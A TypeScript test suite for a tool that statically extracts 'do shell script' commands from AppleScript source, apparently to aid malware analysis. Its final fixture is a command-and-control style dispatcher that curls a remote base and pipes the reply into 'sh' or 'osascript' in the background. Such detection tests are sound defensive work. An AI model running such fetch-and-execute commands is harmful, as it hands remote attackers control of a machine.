import assert from "node:assert/strict";
import test from "node:test";

import { analyzeSource } from "../src/analyze.js";

const sinks = (source: string) => analyzeSource(source).shellSinks;
const commands = (source: string) => sinks(source).map(sink => sink.command);

test("renders a static sink as proven", () => {
  const [sink, ...rest] = sinks('do shell script ("wh" & "oami")');
  assert.equal(rest.length, 0);
  assert.equal(sink.status, "proven");
  assert.equal(sink.command, "whoami");
  assert.deepEqual(sink.parts, [{ kind: "text", value: "whoami" }]);
  assert.equal(sink.execution, "unknown");
  assert.equal(sink.truncated, false);
  assert.equal(sink.span.start.line, 1);
  assert.equal(sink.span.start.column, 17);
});

test("propagates a partially dynamic local", () => {
  const [sink] = sinks('set u to "https://" & host & "/"\ndo shell script "curl " & quoted form of u');
  assert.equal(sink.status, "symbolic");
  assert.equal(sink.command, "curl 'https://⟨host⟩/'");
  assert.deepEqual(sink.parts, [
    { kind: "text", value: "curl 'https://" },
    { kind: "dynamic", expression: "host" },
    { kind: "text", value: "/'" },
  ]);
  assert.equal(sink.span.start.line, 2);
});

test("uses a never-assigned property inside a handler", () => {
  assert.deepEqual(commands('property k : "abc"\non f()\n  do shell script "echo " & k\nend f'), ["echo abc"]);
});

test("does not treat a reassigned property as constant", () => {
  assert.deepEqual(commands('property k : "abc"\non f()\n  do shell script "echo " & k\nend f\nset k to x'), ["echo ⟨k⟩"]);
  assert.deepEqual(commands('property k : "abc"\ncopy x to k\ndo shell script "echo " & k'), ["echo ⟨k⟩"]);
});

test("handler parameter shadows a property", () => {
  assert.deepEqual(commands('property k : "abc"\non f(k)\n  do shell script "echo " & k\nend f\ndo shell script "echo " & k'), ["echo ⟨k⟩", "echo abc"]);
});

test("forgets a reassigned value at block boundaries", () => {
  const [sink] = sinks('set c to "a"\nrepeat\n  do shell script c\n  set c to x\nend repeat');
  assert.equal(sink.command, "⟨c⟩");
  assert.equal(sink.status, "unknown");
});

test("result of do shell script is unknown", () => {
  assert.deepEqual(commands('set r to "x"\nset r to do shell script "id"\ndo shell script "echo " & r'), ["id", "echo ⟨r⟩"]);
});

test("exact shell quoting for a static quoted form", () => {
  assert.deepEqual(commands('do shell script "echo " & quoted form of "a\'b"'), ["echo 'a'\\''b'"]);
});

test("maps space and quote constants", () => {
  assert.deepEqual(commands('do shell script "a" & space & quote'), ['a "']);
});

test("ignores do shell script in comments", () => {
  assert.deepEqual(sinks('-- do shell script "x"\n(* do shell script "y" *)\n# do shell script "z"'), []);
});

test("joins a continued sink argument", () => {
  assert.deepEqual(commands('do shell script "a" & ¬\n  "b"'), ["ab"]);
  assert.deepEqual(commands('do shell script "a" &\n  "b"'), ["ab"]);
});

test("compacts and truncates a long dynamic expression", () => {
  const long = `text returned of (display dialog ${"x".repeat(200)})`;
  const [sink] = sinks(`do shell script "echo " & ${long}`);
  const dynamic = sink.parts.find(part => part.kind === "dynamic");
  assert.ok(dynamic && dynamic.kind === "dynamic");
  assert.ok(dynamic.expression.length <= 121);
  assert.ok(dynamic.expression.endsWith("…"));
});

test("keeps a single top-of-handler assignment across later blocks", () => {
  const source = [
    "on f()",
    '  set body to "{" & "x" & "}"',
    "  repeat with h in hosts",
    "    try",
    '      do shell script "curl " & h & " --data " & quoted form of body',
    "    end try",
    "  end repeat",
    "end f",
  ].join("\n");
  assert.deepEqual(commands(source), ["curl ⟨h⟩ --data '{x}'"]);
});

test("does not keep an assignment that is repeated or nested in a block", () => {
  const twice = 'on f()\n  set body to "x"\n  set body to y\n  repeat\n    do shell script body\n  end repeat\nend f';
  const nested = 'on g()\n  if a then\n    set body to "x"\n  end if\n  repeat\n    do shell script body\n  end repeat\nend g';
  const looped = 'on h()\n  repeat\n    set body to "x"\n  end repeat\n  try\n    do shell script body\n  end try\nend h';
  assert.deepEqual(commands(twice), ["⟨body⟩"]);
  assert.deepEqual(commands(nested), ["⟨body⟩"]);
  assert.deepEqual(commands(looped), ["⟨body⟩"]);
});

test("does not carry a handler's single assignment into another handler", () => {
  const source = 'on f()\n  set body to "x"\nend f\non g()\n  try\n    do shell script body\n  end try\nend g';
  assert.deepEqual(commands(source), ["⟨body⟩"]);
});

test("fails closed when a block opener is not recognized", () => {
  const nestedIn = (opener: string, closer: string) =>
    commands(`on f()\n  ${opener}\n    set body to "x"\n  ${closer}\n  repeat\n    do shell script body\n  end repeat\nend f`);
  assert.deepEqual(nestedIn("if a then ", "end if"), ["⟨body⟩"]);
  assert.deepEqual(nestedIn("try\t", "end try"), ["⟨body⟩"]);
  assert.deepEqual(nestedIn("if a ¬\n    then", "end if"), ["⟨body⟩"]);
  assert.deepEqual(nestedIn("tell (path to me)", "end tell"), ["⟨body⟩"]);
});

test("a bare end closes a handler", () => {
  assert.deepEqual(commands('on f()\n  set body to "x"\nend\non g()\n  try\n    do shell script body\n  end try\nend'), ["⟨body⟩"]);
  assert.deepEqual(commands('property k : "abc"\non f()\n  return\nend\non g(k)\n  do shell script "echo " & k\nend'), ["echo ⟨k⟩"]);
});

test("on error binds its variable", () => {
  const local = 'on f()\n  set v to "x"\n  try\n    error "boom"\n  on error v\n  end try\n  try\n    do shell script v\n  end try\nend f';
  assert.deepEqual(commands(local), ["⟨v⟩"]);
  assert.deepEqual(commands('property k : "abc"\ntry\n  error "x"\non error k\nend try\ndo shell script k'), ["⟨k⟩"]);
});

test("keeps the four branches of a task dispatcher distinct", () => {
  const source = [
    'property t : "id1"',
    'repeat',
    '  if r is "a" then',
    '    set c to "curl " & quoted form of base & " -d " & quoted form of ("txid=" & t & "&smodule") & " | osascript"',
    '    do shell script "nohup sh -c " & quoted form of c & " &"',
    '  end if',
    '  if r is "b" then',
    '    set c to "curl " & quoted form of base & " -d " & quoted form of ("txid=" & t & "&shell") & " | sh"',
    '    do shell script "nohup sh -c " & quoted form of c & " &"',
    '  end if',
    'end repeat',
  ].join("\n");
  assert.deepEqual(commands(source), [
    "nohup sh -c 'curl '⟨base⟩' -d 'txid=id1&smodule' | osascript' &",
    "nohup sh -c 'curl '⟨base⟩' -d 'txid=id1&shell' | sh' &",
  ]);
});
